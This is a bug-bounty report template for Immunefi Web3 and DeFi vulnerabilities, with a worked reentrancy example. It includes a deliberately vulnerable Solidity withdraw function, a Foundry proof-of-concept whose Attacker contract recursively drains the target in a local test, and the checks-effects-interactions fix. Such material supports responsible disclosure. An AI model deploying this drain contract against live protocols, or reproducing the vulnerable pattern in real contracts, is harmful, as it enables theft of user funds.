# Immunefi Report Template (Web3 / DeFi)

> For Immunefi smart contract / Web3 bugs. Different from Web2 H1/BC.

---

## Title
`<severity>: <vuln-type> in <contract/protocol> → <impact in $>`

Examples:
- Critical: Reentrancy in MyVault.withdraw → drain entire $50M TVL
- High: Oracle manipulation in YieldFarm → 2x leverage exploit, ~$200K loss

---

## Severity (Immunefi scale)

- **Critical** — Direct loss of funds, permanent freeze of funds, or theft of unclaimed yield
- **High** — Significant fund risk requiring specific conditions
- **Medium** — Limited fund risk OR significant griefing
- **Low** — Minor griefing, gas DoS
- **None** — Informational

---

## Bug Type (Immunefi categories)

Pick one:
- Smart Contract — Loss of user funds
- Smart Contract — Permanent freezing of funds
- Smart Contract — Theft of unclaimed yield
- Smart Contract — Theft of royalty
- Smart Contract — Unbounded gas DoS
- Smart Contract — Time-locked function bypass
- Web/App — User funds at risk
- Web/App — High-risk frontend vulnerability
- Web/App — Site takeover

---

## Affected Asset

- **Network:** `<Ethereum / Arbitrum / Polygon / Base / Optimism / etc.>`
- **Contract address:** `<0x...>`
- **Function(s):** `<function names>`
- **Block of test:** `<block number>`

---

## Summary

<1-2 sentences. The bug + the financial impact estimate.>

---

## Vulnerability Details

### Root Cause

<Code-level explanation of the vulnerability. Reference specific lines.>

```solidity
// Vulnerable code excerpt
function withdraw(uint256 amount) external {
    require(balances[msg.sender] >= amount);
    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);
    balances[msg.sender] -= amount;  // ← state update after external call: REENTRANCY
}
```

### Attack Vector

<How the vulnerability is exploited. Step-by-step from EOA to drained contract.>

---

## Proof of Concept

### Foundry test

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../src/Vulnerable.sol";

contract ExploitTest is Test {
    Vulnerable target;
    Attacker attacker;

    function setUp() public {
        target = new Vulnerable();
        attacker = new Attacker(address(target));

        // Setup: simulate other users' deposits
        vm.deal(address(this), 10 ether);
        target.deposit{value: 10 ether}();

        // Fund attacker
        vm.deal(address(attacker), 1 ether);
    }

    function test_drain() public {
        // Initial: 10 ETH in target, 1 ETH in attacker
        assertEq(address(target).balance, 10 ether);
        assertEq(address(attacker).balance, 1 ether);

        // Exploit
        attacker.exploit{value: 1 ether}();

        // After: attacker drained the target
        assertEq(address(target).balance, 0);
        assertGt(address(attacker).balance, 10 ether);
    }
}

contract Attacker {
    Vulnerable public target;

    constructor(address _target) {
        target = Vulnerable(_target);
    }

    function exploit() external payable {
        target.deposit{value: msg.value}();
        target.withdraw(msg.value);
    }

    receive() external payable {
        if (address(target).balance >= msg.value) {
            target.withdraw(msg.value);  // Recursive call drains
        }
    }
}
```

### Run

```bash
forge test --match-test test_drain -vvv
```

---

## Impact Quantification

- **TVL at risk:** `<$X>`
- **Funds extracted in PoC:** `<amount>`
- **User accounts affected:** `<scope>`
- **Time to fix window:** `<grace period before exploit>`

---

## Recommended Mitigation

```solidity
// Apply checks-effects-interactions pattern
function withdraw(uint256 amount) external {
    require(balances[msg.sender] >= amount);
    balances[msg.sender] -= amount;          // ← state update FIRST
    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);
}

// OR add ReentrancyGuard
function withdraw(uint256 amount) external nonReentrant {
    // ...
}
```

---

## Ethical Conduct

- All testing on **forked mainnet** (Foundry / Tenderly) — never live mainnet
- No real funds at risk during PoC
- Will provide cleanup / disclosure timeline as agreed with the program

---

## Additional Context

- Related disclosed reports: `<links>`
- Similar vulns in same codebase: `<list>`
- Documented edge cases tested: `<list>`
